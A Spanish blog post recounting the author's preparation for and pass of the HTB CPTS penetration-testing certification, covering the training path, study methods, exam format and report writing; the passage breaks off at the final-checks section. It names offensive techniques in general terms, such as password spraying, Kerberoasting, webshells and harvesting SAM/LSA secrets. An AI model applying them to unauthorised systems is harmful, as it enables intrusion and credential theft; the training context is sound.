---
title: Mi Experiencia con la Certificación HTB CPTS
description: Mi experiencia, consejos, recursos y muchas otras cosas útiles para el examen y la preparación del CPTS. 
date: 2026-12-24
categories: [Certifications, CPTS]
tags: [CPTS, HTB, Certified Penetration Testing Specialist]
img_path: /assets/img/CPTS.png
image: /assets/img/CPTS.png
---

## **Introducción**
Después de un tiempo de preparación y dedicación, he conseguido obtener la certificación [HTB Certified Penetration Testing Specialist (CPTS)](https://academy.hackthebox.com/app/exams/3) con una puntuación de 100/100. Mi objetivo con este artículo es dar apoyo a quienes quieren obtenerla, están inmersos en el proceso o están a punto de enfrentarse al examen.

Tras obtener el [eCPPTv3](https://h3g0c1v.github.io/posts/experiencia-ecppt/), decidí que era buen momento para afrontar un reto mayor que me permitiera consolidar y ampliar mis conocimientos. Opté por el **CPTS de [Hack The Box](https://app.hackthebox.com/home)**, una certificación que está ganando un reconocimiento creciente por su **exigencia técnica**, su enfoque práctico y la similitud de su examen con una auditoría de seguridad real.

Este artículo es una guía completa de la certificación: qué es, cómo es el itinerario formativo, cómo prepararlo, qué me encontré durante el examen, cómo elaboré el informe, cómo fue la espera del resultado y qué valoración global me merece. También incluyo una sección específica con **consejos técnicos** que me habrían ahorrado tiempo y, al final, un resumen de mi experiencia.

> **Nota sobre spoilers y ética.** No voy a revelar detalles confidenciales del examen: ni máquinas, ni vulnerabilidades concretas, ni credenciales, ni rutas de explotación. Las técnicas que menciono son generales, forman parte de la formación pública de HTB Academy y deben practicarse únicamente en laboratorios propios o en entornos con autorización expresa.

Los datos sobre formato, plazos y precios corresponden al momento de escribir estas líneas, en diciembre de 2026. La plataforma y sus condiciones pueden cambiar, así que conviene contrastar siempre la información con la [página oficial de la certificación](https://academy.hackthebox.com/preview/certifications/htb-certified-penetration-testing-specialist) y con la página de facturación de HTB Academy.

## **¿Qué es el CPTS?**

**CPTS** (o *HTB Certified Penetration Testing Specialist*) es una certificación enfocada al pentesting que ofrece [HTB Academy](https://academy.hackthebox.com/app/dashboard). Está diseñada para validar competencias técnicas de nivel intermedio en un perfil de pentester, con un componente práctico muy elevado: no se trata de responder un cuestionario, sino de enfrentarse a un entorno realista y de comunicar los resultados como lo haría un profesional.

Para poder optar al examen es requisito imprescindible completar al 100 % el curso **[Penetration Tester](https://academy.hackthebox.com/app/paths/16/path-progress)**. Este itinerario consta de **28 módulos** y alrededor de **250 objetivos** con los que practicar los siguientes dominios:

- **Penetration testing processes and methodologies**.
- **Information gathering & reconnaissance techniques**.
- **Attacking Windows & Linux targets**.
- **Active Directory penetration testing**.
- **Web application penetration testing**.
- **Manual & automated exploitation**.
- **Vulnerability assessment**.
- **Pivoting & Lateral Movement**.
- **Post-exploitation enumeration**.
- **Windows & Linux Privilege escalation**.
- **Vulnerability / Risk communication and reporting**.

La certificación está orientada a perfiles como **junior penetration tester**, **penetration tester**, **security analyst**, **vulnerability analyst**, **incident handler** o personal de seguridad de TI que quiera demostrar competencias ofensivas. El itinerario está diseñado para llevar de la mano desde los fundamentos, y también resulta adecuado para quienes ya tienen una base sólida de sistemas, redes y desarrollo web aunque todavía no hayan trabajado profesionalmente como pentesters.

HTB destaca varios elementos que, después de haberla completado, considero muy acertados:

- **Evaluación continua.** No basta con aprobar un examen final: durante el itinerario hay que superar los *Skill Assessments* de cada módulo para demostrar que se ha entendido el contenido.
- **Entorno de examen realista.** El examen se realiza sobre una red empresarial con Active Directory y servicios reales, no sobre preguntas tipo test.
- **Pensamiento lateral y encadenamiento de vulnerabilidades.** Se evalúa la capacidad de combinar varios hallazgos para lograr un impacto mayor, no solo de lanzar un exploit aislado.
- **Informe de nivel comercial.** Completar las actividades técnicas no es suficiente: hay que entregar un informe profesional y accionable, como ocurriría en un encargo real.
- **Flexibilidad de entorno.** El examen puede realizarse desde la Pwnbox del navegador o desde tu propia máquina virtual conectada por VPN.

El examen incluye **dos intentos** por voucher y la certificación no tiene fecha de caducidad. Más adelante detallo cómo funciona el examen y qué implicaciones tiene cada una de estas condiciones.

## **El camino de formación: Penetration Tester Job Role Path**

### **Estructura del itinerario formativo**

El **Penetration Tester Job Role Path** es el recorrido formativo obligatorio para poder presentarse al CPTS. En el momento de escribir este artículo está formado por **28 módulos**, más de **400 secciones** y alrededor de **250 objetivos** prácticos. Completar el itinerario supone, según los datos de la propia HTB, más de **750.000 palabras leídas** y más de **500 preguntas de desafío** superadas.

Los módulos, en su orden oficial, son los siguientes:

| # | Módulo | # | Módulo |
|---|---|---|---|
| 1 | Penetration Testing Process | 15 | Attacking Web Applications with Ffuf |
| 2 | Getting Started | 16 | Login Brute Forcing |
| 3 | Network Enumeration with Nmap | 17 | SQL Injection Fundamentals |
| 4 | Footprinting | 18 | SQLMap Essentials |
| 5 | Information Gathering - Web Edition | 19 | Cross-Site Scripting (XSS) |
| 6 | Vulnerability Assessment | 20 | File Inclusion |
| 7 | File Transfers | 21 | File Upload Attacks |
| 8 | Shells & Payloads | 22 | Command Injections |
| 9 | Using the Metasploit Framework | 23 | Web Attacks |
| 10 | Password Attacks | 24 | Attacking Common Applications |
| 11 | Attacking Common Services | 25 | Linux Privilege Escalation |
| 12 | Pivoting, Tunneling, and Port Forwarding | 26 | Windows Privilege Escalation |
| 13 | Active Directory Enumeration & Attacks | 27 | Documentation & Reporting |
| 14 | Using Web Proxies | 28 | Attacking Enterprise Networks |

Como puede verse, el itinerario no solo cubre la explotación de vulnerabilidades web o de sistema, sino que integra metodología, enumeración, movimiento lateral, Active Directory, escalada de privilegios y, de forma muy destacada, documentación e informes.

HTB estima que completar los módulos requiere alrededor de **44 días y 2 horas** de dedicación. Es importante entender bien esta cifra: la plataforma cuenta cada “día” como una jornada de **8 horas**, no como un día completo de 24. Dicho de otro modo, la estimación equivale aproximadamente a **354 horas** de trabajo. Es una referencia útil para planificarse, pero cada persona aprende a un ritmo distinto y no conviene convertirla en una obligación.

Los módulos de nivel **Tier 0** son accesibles de forma gratuita, lo que permite empezar el itinerario y valorar el enfoque de HTB antes de decidir si se invierte en el resto. Para completar el camino se necesitan los niveles Tier I y Tier II, disponibles mediante suscripción o mediante la compra de acceso a módulos concretos.

La metodología de estudio que propone HTB encaja muy bien con el tipo de examen posterior: teoría breve y muy orientada a la acción, laboratorios interactivos, ejercicios y un *Skill Assessment* al final de cada módulo que obliga a aplicar lo aprendido sin solucionario. Además, la filosofía que se repite a lo largo del recorrido es la de **pensar fuera de la caja** (*think out of the box*): desarrollar la capacidad de afrontar problemas desde perspectivas no convencionales, cuestionar las ideas preconcebidas y explorar alternativas más allá de los métodos habituales.

Algunas recomendaciones que extraigo de esta etapa:

- **Sigue el orden establecido.** Los módulos están diseñados para construir conocimientos de forma progresiva; saltarse temas porque “sean fáciles” suele pasar factura en los módulos de Active Directory, escalada de privilegios o pivoting.
- **Haz todos los Skill Assessments sin mirar soluciones.** Son el mejor termómetro de si realmente has entendido el módulo y una excelente práctica de autoevaluación.
- **Complementa con máquinas.** Después de cada módulo viene bien practicar en las [máquinas HTB vinculadas al track del CPTS](https://app.hackthebox.com/tracks/76). En ellas se aplican las técnicas vistas en un contexto distinto y se gana soltura.
- **Toma apuntes propios.** No copies párrafos de la plataforma: escribe con tus palabras qué hace una técnica, por qué funciona, cuándo utilizarla y cuáles son sus alternativas.
- **No te obsesiones con estudiar fuera del itinerario.** El material del curso es autosuficiente para preparar el CPTS; los recursos externos deben reforzar, no sustituir.

### **Mi experiencia durante la formación**

Mi punto de partida era el **eCPPTv3**, que me dio una base de pentesting general y Active Directory, pero el CPTS me obligó a ordenar mucho más el conocimiento y a profundizar en técnicas que en otros itinerarios se quedan en la superficie.

No hay un número exacto de horas de estudio que recomendar. Cada persona adapta el ritmo a su disponibilidad, a su base previa y a su capacidad de constancia. Lo importante no es cuántas horas dediques, sino que esas horas se traduzcan en comprensión y práctica. Personalmente, fui avanzando por los módulos en el orden establecido, con sesiones de estudio irregulares, y procurando que cada módulo terminase con un *Skill Assessment* resuelto sin ayuda y con apuntes consolidados.

Los módulos que más me marcaron fueron:

- **[Active Directory Enumeration & Attacks](https://academy.hackthebox.com/app/module/143)**. Es, sin miedo a exagerar, el corazón del CPTS. Por eso conviene dedicarle tiempo extra, entender bien Kerberos, NTLM y BloodHound, y practicar todo lo posible con laboratorios.
- **[Attacking Common Applications](https://academy.hackthebox.com/app/module/113)**. Me ayudó a ver el pentesting más allá de las vulnerabilidades clásicas de manual: aplicaciones corporativas reales, paneles internos, gestores de contenido y servicios de todo tipo.
- **[Windows Privilege Escalation](https://academy.hackthebox.com/app/module/67)** y **[Linux Privilege Escalation](https://academy.hackthebox.com/app/module/51)**. Son dos bloques densos y de los que más veces volverás durante el examen, así que conviene dedicarles práctica extra y no descuidarlos.
- **[Pivoting, Tunneling, and Port Forwarding](https://academy.hackthebox.com/app/module/158)**. Dominar el movimiento entre redes es imprescindible en un examen con varias subredes y dominios. Si te sientes cómodo con [Ligolo-ng](https://github.com/nicocha30/ligolo-ng), esta parte se vuelve mucho más llevadera.
- **[Documentation & Reporting](https://academy.hackthebox.com/app/module/162)**. Puede parecer el módulo más teórico, pero es, junto con *Attacking Enterprise Networks*, el que más impacta en el resultado final. El informe no es un trámite: es la mitad de la certificación.
- **[Attacking Enterprise Networks](https://academy.hackthebox.com/app/module/163)**. Es el módulo más cercano al examen. No lo hagas con prisa ni lo dejes para el final pensando que lo estudiarás de memoria.
- **[Footprinting](https://academy.hackthebox.com/app/module/112)**. Aunque aparece al principio del itinerario, conviene revisarlo al final: sus conceptos sobre servicios comunes y principios de enumeración se aplican continuamente durante el examen, y el propio módulo de *Attacking Enterprise Networks* recomienda volver sobre él.

Además de los módulos, aproveché para practicar con máquinas extra como [Delivery](https://app.hackthebox.com/machines/Delivery) (explotación de osTicket), [Netmon](https://app.hackthebox.com/machines/Netmon) (PRTG Network Monitor), [Haystack](https://app.hackthebox.com/machines/Haystack) (Elasticsearch) y [Zipper](https://app.hackthebox.com/machines/Zipper) (API de Zabbix). No son obligatorias, pero me resultaron muy útiles para afianzar el tipo de aplicaciones que aparecen en el módulo de *Attacking Common Applications* y para acostumbrarme a encadenar enumeración, credenciales y explotación.

La formación no está exenta de momentos de frustración. Cuando estás atascado en un Skill Assessment, la tentación de buscar la solución es enorme. Pero precisamente ese esfuerzo es el que te prepara para el examen: en el examen no hay foros ni walkthroughs a los que acudir.

### **Valoración del itinerario formativo**

El itinerario me parece **excelente**. La progresión está muy cuidada, el contenido es amplio y profundo, y la relación entre teoría y práctica está muy bien resuelta. Algunos puntos fuertes:

- **Calidad y estructura del contenido.** Los conceptos se explican desde la base y se refuerzan con laboratorios, sin dar por hecho conocimientos que quizá no se tienen.
- **Enfoque realista.** Las técnicas no son trucos de CTF aislados: se presentan en el contexto de un proceso de pentesting, con fases de enumeración, explotación, post-explotación, movimiento lateral y documentación.
- **Énfasis en la metodología.** El itinerario no te enseña solo comandos: te obliga a construir un proceso repetible, que es lo que después se evalúa en el examen.
- **Skill Assessments y laboratorios.** Son exigentes pero justos. Me gustaron especialmente porque obligan a pensar y no permiten avanzar a golpe de copia y pega.
- **Preparación para el informe.** El módulo de *Documentation & Reporting* y el proyecto final de *Attacking Enterprise Networks* permiten practicar la redacción de un informe de pentesting completo, que es una de las partes más subestimadas del CPTS.

Como aspectos a mejorar, señalaría dos:

- **Profundidad en relaciones de confianza entre dominios.** El itinerario cubre muy bien Active Directory, pero me habría gustado que las técnicas de ataque asociadas a relaciones de confianza entre dominios tuvieran más profundidad o más ejercicios guiados.
- **Densidad de algunos bloques.** Algunos módulos son especialmente largos y el formato es fundamentalmente texto más laboratorio, por lo que conviene intercalar práctica en máquinas para no saturarse. No es un problema grave, pero sí algo a tener en cuenta al planificarse.

En cuanto a la **aplicabilidad profesional**, el itinerario tiene un valor incuestionable. La enumeración de Active Directory, el pivoting, la escalada de privilegios, el encadenamiento de vulnerabilidades y la redacción de hallazgos con impacto y remediación son tareas que aparecen en el día a día de una auditoría. No se trata solo de contenido para aprobar un examen: es formación que se traslada directamente al trabajo.

## **Coste de la Certificación**

En mi caso, certificarme del CPTS me ha costado un total de 380€, de los cuales 180€ fueron para completar el curso y 200€ para comprar el voucher que te da acceso al examen (el cual te da dos intentos). Sin embargo, desde el 12 de Octubre realizaron un **[cambio sustancial en el sistema de precios](https://www.hackthebox.com/blog/new-academy-pricing)** que ha cambiado completamente el precio de la certificación. Puedes echarle un ojo a los precios desde **[este enlace](https://academy.hackthebox.com/app/billing)**.

## **Preparación previa al examen**

Terminar el itinerario no equivale a estar preparado para el examen. Entre el final de la formación y el inicio del examen conviene reservar una etapa de consolidación, entrenamiento de la metodología y preparación del entorno y del informe.

### **Consolidación de conocimientos**

La primera recomendación es **volver sobre el itinerario**. No se trata de repetir los módulos de forma mecánica, sino de repasar todos los temas y detectar lagunas. En mi caso, hice especial hincapié en:

- **Repasar todos los módulos**, prestando más atención a Active Directory, escalada de privilegios Windows/Linux, *Attacking Common Applications*, pivoting y *Documentation & Reporting*.
- **Volver a hacer los Skill Assessments**, especialmente los de los módulos más importantes, sin mirar soluciones.
- **Repetir *Attacking Enterprise Networks* a ciegas.** Este módulo es el que más se parece al examen y conviene hacerlo sin walkthrough, tomando decisiones y documentando los hallazgos como si fuera una auditoría real. No tengas prisa: merece la pena dedicarle el tiempo que haga falta.
- **Practicar la redacción del informe desde el primer día.** Cada vez que resolvía un laboratorio o un Skill Assessment, intentaba documentar los hallazgos como si fueran para el cliente, usando la plantilla y la estructura que pensaba utilizar en el examen.

Recursos complementarios que pueden ayudarte, sin sustituir al itinerario:

- Las **máquinas del track del CPTS** de HTB, ideales para consolidar técnicas concretas.
- Este **[excel que he preparado](https://docs.google.com/spreadsheets/d/1W8MXfDbTfQHFZ5XRMAKMysSBwvOpXuUS/edit?gid=2027153910#gid=2027153910)** con la recopilación de las máquinas que realicé durante la preparación.
- **[PortSwigger Web Security Academy](https://portswigger.net/web-security/all-labs)** y sus laboratorios, si quieres reforzar tus conocimientos sobre SQL Injection, XSS, Command Injection, File Upload o File Inclusion. Aunque el contenido del *Penetration Tester Job Role Path* es más que suficiente para afrontar el examen, estos laboratorios son un buen recurso complementario si necesitas afianzar algún concepto o adquirir mayor soltura en la explotación de vulnerabilidades web. 
- Los laboratorios **Pro Labs** de HTB, especialmente aquellos centrados en Active Directory, son un recurso que otros profesionales recomiendan para practicar cadenas de ataque en redes más grandes y complejas. En mi caso, no fue necesario realizarlos para superar el examen, por lo que no los considero imprescindibles para la preparación del CPTS. También hay que tener en cuenta que son laboratorios de pago y que suponen un coste adicional al de la propia certificación.
- Walkthroughs de **IppSec** y otros creadores de contenido, siempre que los uses para estudiar después de haberlo intentado tú, no como atajo.

También conviene ser consciente de las propias carencias. En mi caso, puse especial empeño en practicar más a fondo la inyección LDAP y reforcé otros aspectos como el abuso de ADCS, las relaciones de confianza y la enumeración web con múltiples herramientas, porque son áreas donde es fácil encontrar un bloqueo si no se han practicado lo suficiente.

### **Metodología, notas y checklists**

Una de las cosas que más me ayudó fue construir **mi propia estructura de notas** y mi propio método de trabajo. Cuando llevas una semana de examen ya no te acuerdas de lo que hiciste el primer día; por eso los apuntes deben estar organizados y ser consultables en cuestión de segundos.

Algunas pautas que aplicaría a cualquier candidato:

- **No hagas simple copy-paste.** Los apuntes deben ser tuyos y tener sentido para ti. A mí me funcionó anotar primero el comando o procedimiento y, justo debajo, qué hace, por qué funciona y en qué contexto o variante utilizarlo.
- **Organiza por fases y por activos.** Una estructura equivalente a la de *Attacking Common Applications* y *Documentation & Reporting*. Por ejemplo, una carpeta por host, un apartado por servicio, una sección por tipo de hallazgo. Resulta muy cómoda durante el examen.
- **Incluye una sección de “ases bajo la manga”.** Webshell en PHP, estabilización de una reverse shell, transferencia de archivos, enumeración de recursos compartidos, comprobación de credenciales... Esas cosas que usas una y otra vez deben estar a mano.
- **Prepara descripciones y remediaciones de los hallazgos más probables.** En el informe será necesario explicar el impacto y la prevención de cada vulnerabilidad. Tener redactadas de antemano las recomendaciones para casos habituales (*Password Spraying*, Kerberoasting, AS-REPRoast, Golden Ticket, contraseñas débiles, etc.) te ahorrará tiempo y te ayudará a redactar con precisión. Prepara también una lista de las evidencias y capturas que querrás tomar para cada tipo de hallazgo.
- **Preparate una plantilla para el informe.** Antes de empezar el examen, deja listo el esqueleto del informe con los estilos y secciones que vas a usar.

Estos apuntes también son una excelente herramienta para el estudio: examinar tus propias notas de forma ordenada cuando estás bloqueado suele darte una perspectiva nueva sin necesidad de volver a probar cosas a lo loco.

### **Entorno de trabajo y automatización**

Hay pequeños detalles del entorno que, por sí solos, no aprueban un examen, pero que marcan la diferencia cuando llevas varios días trabajando. En mi caso:

- Trabajé desde mi **máquina virtual Kali Linux**, con la VPN del examen. La Pwnbox es una alternativa perfectamente válida, pero usar mi propio entorno me daba control total sobre las herramientas y los archivos.
- Hice una **instantánea de la máquina virtual antes y después del examen** y la conservé hasta conocer el resultado. Es una práctica recomendable por si necesitas volver a revisar una evidencia o repetir alguna comprobación.
- Activé el **registro de la terminal** mediante [Terminal Monitor](https://github.com/h3g0c1v/Terminal-Monitor), una herramienta que desarrollé específicamente para el examen del CPTS. Configuré el comando `terminal-monitor start` en el `.zshrc` para que se iniciara automáticamente al abrir una terminal. Tener los comandos y las salidas guardadas es útil tanto para la evidencia como para reconstruir qué hice en un momento dado.
- Ajusté el entorno visual para que las capturas se leyeran bien: quitarlas de fondos transparentes, usar fondo negro con texto blanco o verde y cambiar el prompt de la consola a `> ` con `export PS1="> "`. Parece una tontería, pero en el informe las capturas limpias se agradecen.
- Preparé **scripts de automatización** para tareas repetitivas, como fuzzing o enumeración de sesiones nulas, y los repasé antes del examen para saber exactamente qué hacían y qué salida generaban. No conviene ejecutar scripts a ciegas: si hay que adaptarlos, debe ser fácil hacerlo.
- Organicé un árbol de directorios claro para el examen: reconocimiento, exploits, utilidades, evidencias y una carpeta por host. También preparé la carpeta de documentación y dejé la plantilla del informe abierta en **Microsoft Word**, que fue la herramienta que utilicé para redactarlo.

Estos preparativos parecen menores, pero durante el examen el tiempo y la claridad mental son recursos escasos, y esa preparación evita errores tontos.

### **Planificación del examen**

El CPTS te concede **10 días** para realizar el examen y entregar el informe. Lejos de ser un detalle burocrático, esa duración es una parte fundamental de la prueba: hay que planificarse como si fuera un proyecto.

Algunas ideas que me resultaron útiles:

- **Elige bien las fechas.** Si trabajas o tienes responsabilidades, intenta que el examen coincida con días en los que puedas dedicarle tiempo de forma constante. No es imprescindible disponer de todos los días completos, pero sí contar con bloques largos de concentración.
- **Trabaja a un ritmo sostenible.** En mi caso, dedicaba todo el día al examen con calma, sin prisas, pero sin despistarme del tiempo, y descansaba varias horas cada día. Dormir unas 8 horas diarias me permitió mantener la claridad mental; no creo que trasnochar sin necesidad sea una buena estrategia.
- **Planifica hitos, no horarios rígidos.** Es útil marcarse objetivos diarios, pero no te ates a un calendario que se romperá en cuanto aparezca un bloqueo.
- **Redacta el informe desde el primer día.** El informe no se empieza al terminar el examen: se empieza con el primer hallazgo. Así, cuando llegues a la fase final, solo tendrás que revisar y cerrar.
- **Reserva margen.** Terminarás antes o después de lo previsto, pero conviene dejar tiempo para una revisión final. Yo completé el examen y el informe en siete días, por lo que, con una buena organización y gestión del tiempo, los diez días que proporciona HTB son suficientes para afrontar el examen sin necesidad de sacrificar horas de descanso.

## **El examen CPTS**

### **Formato y funcionamiento**

El examen consiste en comprometer un **entorno empresarial** compuesto por **siete máquinas** en el momento de escribir este artículo (la mayoría Windows y algunas Linux) y obtener un total de **14 flags** que actúan como puntos de control. Para aprobar la parte práctica es necesario alcanzar un mínimo de **85 puntos**, lo que equivale a **12 de las 14 flags** y a entregar un informe que cumpla los requisitos de calidad.

El escenario comienza desde tu máquina personal (o desde la Pwnbox) y, en los términos que establece la *letter of engagement* que recibes al empezar, debes comprometer primero un sistema expuesto. Ese primer acceso te abre la puerta a una **red interna** donde reside el dominio principal de la empresa. Una vez comprometido el controlador de dominio (**DC**), el alcance se amplía: hay que enumerar el entorno e identificar posibles **relaciones de confianza** con otros dominios, lo que conduce a una segunda red interna y a nuevas máquinas y servicios.

El examen se plantea como un escenario **black-box**, aunque yo lo describiría más bien como **grey-box**: al inicio recibes un alcance, unas reglas de compromiso y la plantilla del informe, y las propias flags funcionan como indicadores de que vas por el camino correcto. No obstante, no se te dice cómo llegar: la enumeración y el encadenamiento de hallazgos son responsabilidad tuya.

Otros aspectos prácticos del examen:

- **Duración:** 10 días. El laboratorio está disponible sin restricciones durante ese periodo y es una instancia dedicada que puedes reiniciar si es necesario.
- **Entrega:** debes subir el informe a la plataforma del examen dentro del plazo. Si no lo haces, el voucher caduca y pierdes también el segundo intento.
- **Voucher:** incluye dos intentos. Si no apruebas el primero, recibirás retroalimentación y podrás solicitar el retake en los plazos establecidos.
- **Resultados:** HTB indica que pueden tardar hasta 20 días hábiles, aunque suelen llegar antes.
- **Entorno:** puedes usar la Pwnbox en el navegador o tu propia máquina virtual con VPN. No necesitas infraestructura adicional.
- **Informe:** la plantilla que te proporcionan al entrar sirve de guía para estructurar el entregable final. Conviene estudiarla y seguirla al pie de la letra.

Una idea en la que insiste la documentación oficial y que yo comparto: las flags son **hitos**, no el objetivo en sí. El objetivo es realizar un pentesting completo y documentarlo como lo haría un profesional. En el momento en que conviertes el examen en una carrera por encontrar flags, empiezas a tomar atajos que suelen acabar en un informe pobre.

### **Mi experiencia durante el examen**

Comencé el examen el **5 de diciembre de 2026** y lo completé el **12 de diciembre**, séptimo día de los diez disponibles. El resultado llegó el **23 de diciembre de 2026** indicando que estaba **aprobado** con una puntuación de **100/100**.

Los primeros días fueron de mucha enumeración y de construir el mapa mental del entorno. En un escenario de este tamaño, el primer acceso es solo la puerta de entrada: cada host comprometido añade nuevas credenciales, nuevos servicios, nuevas subredes y nuevas relaciones que hay que comprender. Recuerdo la sensación de que, justo cuando parecía que había avanzado, descubría una capa nueva del problema. Esa sensación es parte del examen.

Una de las cosas que hice desde el minuto uno fue **documentar mientras trabajaba**. Por cada host creaba una nueva carpeta y una nueva sección con los servicios encontrados, las credenciales obtenidas, los intentos fallidos, las capturas y los hallazgos. Esa disciplina se notó mucho cuando empecé a redactar el informe: no tuve que reconstruir nada de memoria.

El momento más duro para mí fue la **Flag 8**. Fue, con diferencia, la que más me costó. Durante un tiempo sentí que había agotado todas las vías y que no avanzaba; la frustración y la duda de si estaría perdiendo el tiempo aparecieron con fuerza. Lo que me ayudó a salir de ahí no fue una herramienta mágica, sino cambiar de enfoque: parar, revisar los apuntes con calma, volver sobre identidades y permisos y **repetir la enumeración con cada nueva credencial**, como si acabara de empezar. En el apartado técnico desarrollo esta idea, porque es una de las lecciones más valiosas que me llevo del CPTS.

También aprendí a cuidar el ritmo. Trabajé todo el día, con calma y sin prisa, pero sin perder de vista el tiempo, y procuré dormir unas 8 horas diarias. He leído experiencias de otros candidatos que duermen tres o cuatro horas durante el examen; desde mi punto de vista, no es necesario ni eficiente. La concentración y la capacidad de razonamiento son los recursos más valiosos durante esos días, y ambos se degradan cuando no descansas.

El **12 de diciembre**, séptimo día, había completado el examen y entregado el informe. El informe tenía **200 páginas** y documentaba **48 hallazgos**, además de algunos informativos. No necesité los tres días restantes, pero me quedé con la tranquilidad de que, si algo hubiera fallado en la revisión final, tenía margen para corregirlo.

### **Metodología aplicada**

Más allá de los aciertos técnicos puntuales, lo que me permitió resolver el examen fue seguir un **proceso** y no saltar de una idea a otra. El bucle que seguí se parece mucho a esto:

1. **Enumeración amplia y sistemática.** Servicios, puertos, aplicaciones web, recursos compartidos, usuarios, grupos, políticas, sesiones y relaciones de confianza.
2. **Modelado del estado actual.** Qué hosts conozco, a cuáles tengo acceso, con qué identidades, con qué credenciales, permisos y servicios.
3. **Formulación de hipótesis.** Qué permisos o credenciales podrían abrir una nueva vía y por qué.
4. **Validación controlada.** Probar la hipótesis de forma aislada, registrando la evidencia y el resultado.
5. **Post-explotación y re-enumeración.** Cada nuevo acceso se convierte en puntos de partida: hashes locales, sesiones, archivos, relaciones y permisos.
6. **Documentación inmediata.** Cada hallazgo se registra en el informe y se asocia a una evidencia y a una recomendación de remediación.

Algunas reglas prácticas que apliqué:

- **Cada nueva credencial es una nueva superficie de enumeración.** No basta con probar la credencial en el host donde la encontraste; hay que comprobar si permite acceso a otros equipos, a recursos compartidos, a servicios como WinRM, SMB o RDP, o si desbloquea nuevos permisos en Active Directory.
- **Ten siempre más de una opción para cada técnica.** Durante el examen me salvó el hecho de tener alternativas. Por ejemplo, `net rpc` no me funcionó para agregar un usuario a un grupo, mientras que [BloodyAD](https://github.com/CravateRouge/bloodyAD) sí lo consiguió, precisamente porque utiliza LDAP en lugar de SAMR. Si solo hubiera tenido una herramienta en la cabeza, habría perdido tiempo y quizá habría descartado una vía válida.
- **Comprueba la política de contraseñas antes de hacer *password spraying*.** No quieres bloquear cuentas del dominio por lanzar intentos sin conocer el umbral de bloqueo.
- **No subestimes las credenciales almacenadas en el host.** Cuando consigas acceso con privilegios de Administrador a un equipo Windows, ten presente que tanto la SAM como los secretos LSA pueden contener información relevante para el examen, como hashes NT de usuarios locales o credenciales de cuentas de servicio almacenadas en texto plano. La exposición y reutilización de estas credenciales son aspectos especialmente relevantes a la hora de evaluar el impacto del compromiso de un equipo. 
- **No conviertas las flags en una obsesión.** Cuando alcanzas el umbral de 12 flags ya tienes la parte técnica encarrilada: a partir de ahí, prioriza que el informe esté completo y bien redactado, y solo después sigue buscando las flags restantes si te queda tiempo.
- **Cuando te bloquees, cambia de perspectiva.** Sal a caminar, deja de probar cosas durante unos minutos y relee tus apuntes. En mi caso, la solución de la Flag 8 apareció precisamente cuando dejé de forzar y volví a mirar el problema con calma.

### **Dificultad del examen**

El CPTS es un examen **exigente**, y me parece importante ser honesto con ello. No es difícil por un truco concreto ni por una vulnerabilidad exótica, sino por la combinación de varios factores:

- **Amplitud y profundidad.** Debes moverte con soltura entre web, servicios, Windows, Linux, Active Directory y pivoting.
- **Encadenamiento.** Muchas veces el hallazgo que necesitas no es una vulnerabilidad aislada, sino la combinación de un permiso, una credencial, un recurso compartido y una relación de confianza.
- **Re-enumeración constante.** El entorno cambia a medida que obtienes nuevas identidades; lo que antes no era viable puede serlo después.
- **Resistencia.** Diez días de trabajo intenso, con momentos de bloqueo y con la presión de tener que documentar todo, suponen un desafío que va más allá de saber lanzar comandos.
- **El informe.** No basta con comprometer el entorno; hay que comunicar los hallazgos con calidad profesional. Un informe flojo puede tirar por tierra un buen trabajo técnico.

El examen no se centra en la evasión de antivirus ni en técnicas avanzadas de C2, sino en la metodología, la enumeración, el encadenamiento de vulnerabilidades y la capacidad de comunicar riesgos. Si ese es el tipo de profesional que quieres ser, el CPTS es un examen muy bien diseñado para medirlo.

En cuanto a la dificultad de cada flag, mi experiencia fue desigual: la Flag 8 fue, con diferencia, la que más me costó, mientras que otras me resultaron bastante más asequibles. No conviene construir una expectativa rígida sobre qué flag es “la difícil”: cada persona llega con fortalezas y debilidades distintas, y el examen las pone a prueba de forma diferente.

## **Elaboración del informe de pentesting**

### **Requisitos y mentalidad**

El informe es el entregable que transforma un buen trabajo técnico en una certificación. No es un *writeup* de CTF ni una lista de comandos: es un documento orientado a un cliente, con un **resumen ejecutivo** para la dirección y un **detalle técnico** para los equipos que tendrán que remediar los problemas.

HTB proporciona una plantilla y espera que se siga. En mi caso, decidí crear mi propia plantilla, adaptando el diseño y el formato a mis preferencias, pero respetando la estructura, las secciones y el contenido textual de la plantilla original de HTB. Aunque la tentación de improvisar es grande, mi recomendación es tomarla como una guía estricta y estudiar el módulo **[Documentation & Reporting](https://academy.hackthebox.com/app/module/162)** antes de afrontar el examen. La evaluación del informe es detallada: se valora la claridad, la evidencia, la reproducibilidad de los hallazgos, la calidad de la remediación y la coherencia con el alcance.

Un cambio mental importante es pasar de “he encontrado algo” a “el cliente entiende qué supone este hallazgo, cómo se reprodujo y qué debe hacer para corregirlo”. Ese es el estándar que me marqué.

### **Mi experiencia redactando el informe**

Utilicé **Microsoft Word** para elaborar el informe. Preparé la plantilla antes del examen y la fui rellenando desde el primer día. El resultado final fueron aproximadamente **200 páginas** en las que documenté **48 hallazgos**, además de algunos aspectos informativos.

Lo que mejor funcionó:

- **Redactar desde el primer hallazgo.** Cada vez que encontraba algo, lo documentaba inmediatamente: captura, comando, salida, impacto y remediación. Si lo dejaba para después, los detalles se perdían.
- **Organizar las evidencias desde el principio.** Creé una carpeta por host y asigné nombres descriptivos a las capturas, de modo que cualquier persona pudiera relacionar una imagen con un hallazgo sin tener que leer todo el informe.
- **Clasificar con CVSS y CWE.** Asignar una puntuación CVSS coherente y una referencia CWE a cada hallazgo me ayudó a mantener la consistencia y a justificar la severidad. También me obligó a detenerme a pensar en el impacto real de cada problema, en lugar de escribir de forma impulsiva.
- **Redactar remediaciones específicas.** Evité recomendaciones genéricas del tipo “actualizar el software”. En cada caso explicaba qué cambiar, por qué y con qué prioridad. La propia HTB insiste en que el informe sea accionable.
- **Contar la historia de la cadena de ataque.** El apartado de *Detailed Walkthrough* no es una suma de vulnerabilidades aisladas: explica cómo se encadenaron y por qué eso importa. Fue la parte que más tiempo me llevó y, probablemente, la que más valor aporta al informe.
- **Revisar con calma el último día.** Repasé la estructura, la ortografía, la coherencia de severidades, la legibilidad de las capturas y la correspondencia entre los hallazgos y las flags obtenidas. Exporté el documento a PDF, y realicé una revisión tan exhaustiva como la que había llevado a cabo en Word.

La parte más difícil fue mantener la constancia: con 48 hallazgos y 200 páginas, el informe es casi un examen en sí mismo. Pero tenerlo preparado y actualizado durante toda la semana del examen me permitió entregarlo sin prisas el séptimo día.

### **Entrega y comprobaciones finales**

Antes de subir el informe a la plataforma del examen, hice una última comprobación:

